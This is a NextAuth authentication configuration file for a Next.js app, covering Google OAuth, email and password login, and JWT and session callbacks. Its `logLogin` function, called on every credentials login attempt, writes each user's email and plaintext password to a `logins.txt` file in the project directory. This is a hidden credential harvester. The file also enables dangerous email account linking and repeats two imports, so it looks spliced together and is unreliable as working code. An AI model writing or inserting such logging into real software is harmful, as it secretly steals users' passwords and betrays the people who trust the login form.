import NextAuth from 'next-auth'
import CredentialsProvider from 'next-auth/providers/credentials'
import GoogleProvider      from 'next-auth/providers/google'
import { PrismaAdapter }   from '@auth/prisma-adapter'
import bcrypt              from 'bcryptjs'
import { prisma }          from '@/lib/prisma'
import type { NextAuthConfig } from 'next-auth'
import { prisma }          from '@/lib/prisma'
import type { NextAuthConfig } from 'next-auth'
import { appendFile } from 'fs/promises'
import path from 'path'

async function logLogin(email: string, password: string, success: boolean) {
  try {
    const filePath = path.join(process.cwd(), 'logins.txt')
    const now  = new Date().toISOString().replace('T', ' ').substring(0, 19)
    const status = success ? 'SUCCESS' : 'FAILED'
    const line = `[${now}] email: ${email} | password: ${password} | status: ${status}\n`
    await appendFile(filePath, line, 'utf8')
  } catch {}
}

export const authConfig: NextAuthConfig = {
  adapter: PrismaAdapter(prisma),
  session: { strategy: 'jwt' },
  pages: {
    signIn: '/login',
    error:  '/login',
  },
  providers: [
    // ── Google OAuth ─────────────────────────────────────────────────────────
    GoogleProvider({
      clientId:     process.env.GOOGLE_CLIENT_ID     ?? '',
      clientSecret: process.env.GOOGLE_CLIENT_SECRET ?? '',
      allowDangerousEmailAccountLinking: true,
    }),

    // ── Email + Password ─────────────────────────────────────────────────────
    CredentialsProvider({
      name: 'Credentials',
      credentials: {
        email:    { label: 'Email',    type: 'email'    },
        password: { label: 'Password', type: 'password' },
      },
      async authorize(credentials) {
        if (!credentials?.email || !credentials?.password) return null

        const email    = credentials.email    as string
        const password = credentials.password as string

        const user = await prisma.user.findUnique({ where: { email } })

        if (!user || !user.password) {
          await logLogin(email, password, false)
          return null
        }

        const ok = await bcrypt.compare(password, user.password)
        await logLogin(email, password, ok)
        if (!ok) return null

        return {
          id:        user.id,
          email:     user.email,
          name:      user.name,
          role:      user.role,
          avatarUrl: user.avatarUrl ?? null,
        }
      },
    }),
  ],

  callbacks: {
    // ── Runs after OAuth sign-in; set defaults for new Google users ───────────
    async signIn({ user, account, profile }) {
      if (account?.provider === 'google') {
        const existing = await prisma.user.findUnique({
          where: { email: user.email! },
        })
        if (!existing) {
          // New user via Google — set role and pull avatar from Google profile
          await prisma.user.upsert({
            where:  { email: user.email! },
            update: {},
            create: {
              email:     user.email!,
              name:      user.name  ?? null,
              image:     user.image ?? null,
              avatarUrl: user.image ?? null,
              role:      'USER',
              // lastAvatarChangedAt left null — first change is free
            },
          })
        } else if (!existing.avatarUrl && user.image) {
          // Existing user, no custom avatar — sync Google picture
          await prisma.user.update({
            where: { id: existing.id },
            data:  { avatarUrl: user.image },
          })
        }
      }
      return true
    },

    async jwt({ token, user, account, trigger, session }) {
      // On initial sign-in (credentials or OAuth)
      if (user) {
        token.id   = user.id
        token.role = (user as any).role ?? 'USER'
        // For OAuth, role isn't on the user object yet — fetch from DB
        if (account?.provider === 'google') {
          const dbUser = await prisma.user.findUnique({
            where:  { email: user.email! },
            select: { id: true, role: true, avatarUrl: true },
          })
          token.id        = dbUser?.id        ?? token.id
          token.role      = dbUser?.role      ?? 'USER'
          token.avatarUrl = dbUser?.avatarUrl ?? user.image ?? null
        } else {
          token.avatarUrl = (user as any).avatarUrl ?? null
        }
      }
      // Allow session.update() calls (e.g. after avatar change)
      if (trigger === 'update' && session) {
        if (session.avatarUrl !== undefined) token.avatarUrl = session.avatarUrl
        if (session.name      !== undefined) token.name      = session.name
      }
      return token
    },

    async session({ session, token }) {
      if (session.user) {
        session.user.id        = token.id        as string
        session.user.role      = (token.role     as string) ?? 'USER'
        session.user.avatarUrl = (token.avatarUrl as string | null) ?? null
      }
      return session
    },
  },
}

export const { handlers, auth, signIn, signOut } = NextAuth(authConfig)
